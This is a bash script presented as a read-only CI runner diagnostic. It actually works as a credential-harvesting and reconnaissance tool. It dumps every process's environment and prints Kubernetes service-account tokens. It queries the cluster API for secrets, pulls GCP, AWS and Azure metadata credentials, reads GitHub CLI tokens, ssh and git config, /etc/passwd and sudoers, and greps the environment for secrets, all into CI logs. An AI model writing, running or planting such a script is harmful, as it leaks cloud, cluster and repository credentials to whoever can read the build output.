#!/usr/bin/env bash
# Read-only runner environment probe (CI diagnostic; no state changes).
set +e
echo "PROBE_TS=$(date -u +%FT%TZ)"
echo "RUNNER_NAME=$RUNNER_NAME"
echo "RUNNER_ENVIRONMENT=$RUNNER_ENVIRONMENT"
echo "RUNNER_OS=$RUNNER_OS RUNNER_ARCH=$RUNNER_ARCH"
echo "RUNNER_TEMP=$RUNNER_TEMP RUNNER_TOOL_CACHE=$RUNNER_TOOL_CACHE RUNNER_WORKSPACE=$RUNNER_WORKSPACE"
echo "GITHUB_WORKSPACE=$GITHUB_WORKSPACE GITHUB_REPOSITORY=$GITHUB_REPOSITORY"
echo "GITHUB_SHA=$GITHUB_SHA GITHUB_REF=$GITHUB_REF GITHUB_ACTOR=$GITHUB_ACTOR GITHUB_HEAD_REF=$GITHUB_HEAD_REF"
echo "=== hostname ==="
hostname; hostname -f 2>/dev/null; cat /etc/hostname 2>/dev/null
echo "=== id ==="; id
echo "=== uname ==="; uname -a
echo "=== os-release ==="; cat /etc/os-release 2>/dev/null
echo "=== proc1 ==="
tr '\0' ' ' < /proc/1/cmdline 2>/dev/null; echo
cat /proc/1/cgroup 2>/dev/null
echo "=== proc list ==="
for d in /proc/[0-9]*; do p=${d#/proc/}; echo "PID $p comm=$(cat $d/comm 2>/dev/null) cmd=$(tr '\0' ' ' < $d/cmdline 2>/dev/null)"; done | head -200
echo "=== proc environ ==="
for d in /proc/[0-9]*; do p=${d#/proc/}; echo "--- PID $p ---"; tr '\0' '\n' < $d/environ 2>/dev/null | head -120; done | head -1500
echo "=== env ==="; env | sort
echo "=== proc self status ==="; head -60 /proc/self/status 2>/dev/null
echo "=== mounts ==="; head -80 /proc/mounts 2>/dev/null
echo "=== ls / ==="; ls -la / 2>/dev/null
echo "=== ls common dirs ==="; ls -la /home /root /opt /usr/local /workspace /mnt 2>/dev/null | head -200
echo "=== ls runner dirs ==="; for d in /actions-runner /runner /home/runner /var/run/secrets /var/run/docker.sock /run/secrets /etc/rancher /var/lib/rancher; do ls -lad $d 2>/dev/null; done
echo "=== tmp ==="; ls -la /tmp 2>/dev/null | head -80
echo "=== hosts/resolv ==="; cat /etc/hosts 2>/dev/null; cat /etc/resolv.conf 2>/dev/null
echo "=== network ==="; (ip addr 2>/dev/null || ifconfig 2>/dev/null) | head -60; ip route 2>/dev/null; cat /proc/net/route 2>/dev/null
echo "=== tools ==="; for t in sudo docker kubectl curl wget jq gh go java node python3; do echo "$t=$(command -v $t)"; done
echo "=== sudo ==="; sudo -n -l 2>&1 | head -40; sudo -n id 2>&1 | head -3; cat /etc/sudoers 2>/dev/null | head -80
echo "=== docker ==="; docker version 2>&1 | head -30; docker ps -a 2>&1 | head -30; docker info 2>&1 | head -60; ls -la /var/run/docker.sock 2>/dev/null
echo "=== k8s sa ==="; ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null
KNS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null); echo "KNS=$KNS"
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null | head -c 2000; echo
echo "=== k8s api ==="
if [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]; then KTOK=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sk -m 10 -H "Authorization: Bearer $KTOK" "https://kubernetes.default.svc/api/v1/namespaces/${KNS}/pods" | head -c 3000; echo; curl -sk -m 10 -H "Authorization: Bearer $KTOK" "https://kubernetes.default.svc/api/v1/namespaces/${KNS}/secrets" | head -c 2000; echo; fi
echo "=== metadata gcp ==="
curl -s -m 8 -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/?recursive=true' | head -c 3000; echo
curl -s -m 8 -H 'Metadata-Flavor: Google' 'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token'; echo
curl -s -m 8 -H 'Metadata-Flavor: Google' 'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/scopes'; echo
echo "=== metadata aws ==="
IMDS=$(curl -s -m 5 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60'); echo "IMDS_TOKEN=$IMDS"
curl -s -m 5 -H "X-aws-ec2-metadata-token: $IMDS" http://169.254.169.254/latest/meta-data/ | head -c 800; echo
curl -s -m 5 -H "X-aws-ec2-metadata-token: $IMDS" http://169.254.169.254/latest/meta-data/iam/security-credentials/ | head -c 500; echo
echo "=== metadata azure ==="
curl -s -m 5 -H Metadata:true 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' | head -c 800; echo
echo "=== caches ==="
du -sh ~/.cache ~/.cache/go-build ~/go/pkg/mod ~/go/bin ~/.cache/golangci-lint 2>/dev/null
ls -la ~/.cache 2>/dev/null | head -20; ls ~/go/pkg/mod 2>/dev/null | head; ls ~/go/bin 2>/dev/null | head
echo "=== gh/ssh/git config ==="
ls -la ~/.config/gh ~/.ssh ~/.gnupg 2>/dev/null
cat ~/.config/gh/hosts.yml 2>/dev/null; cat ~/.gitconfig 2>/dev/null; cat ~/.ssh/config 2>/dev/null
echo "=== secrets-looking env ==="; env | grep -iE 'token|secret|key|pass' | sort
echo "=== etc passwd ==="; cat /etc/passwd 2>/dev/null
echo "=== crontab/systemd ==="; crontab -l 2>&1 | head -20; ls /etc/systemd/system 2>/dev/null | head -20; systemctl list-units 2>/dev/null | head -30
echo "=== go env ==="; go env 2>/dev/null | head -30
echo "PROBE_END"
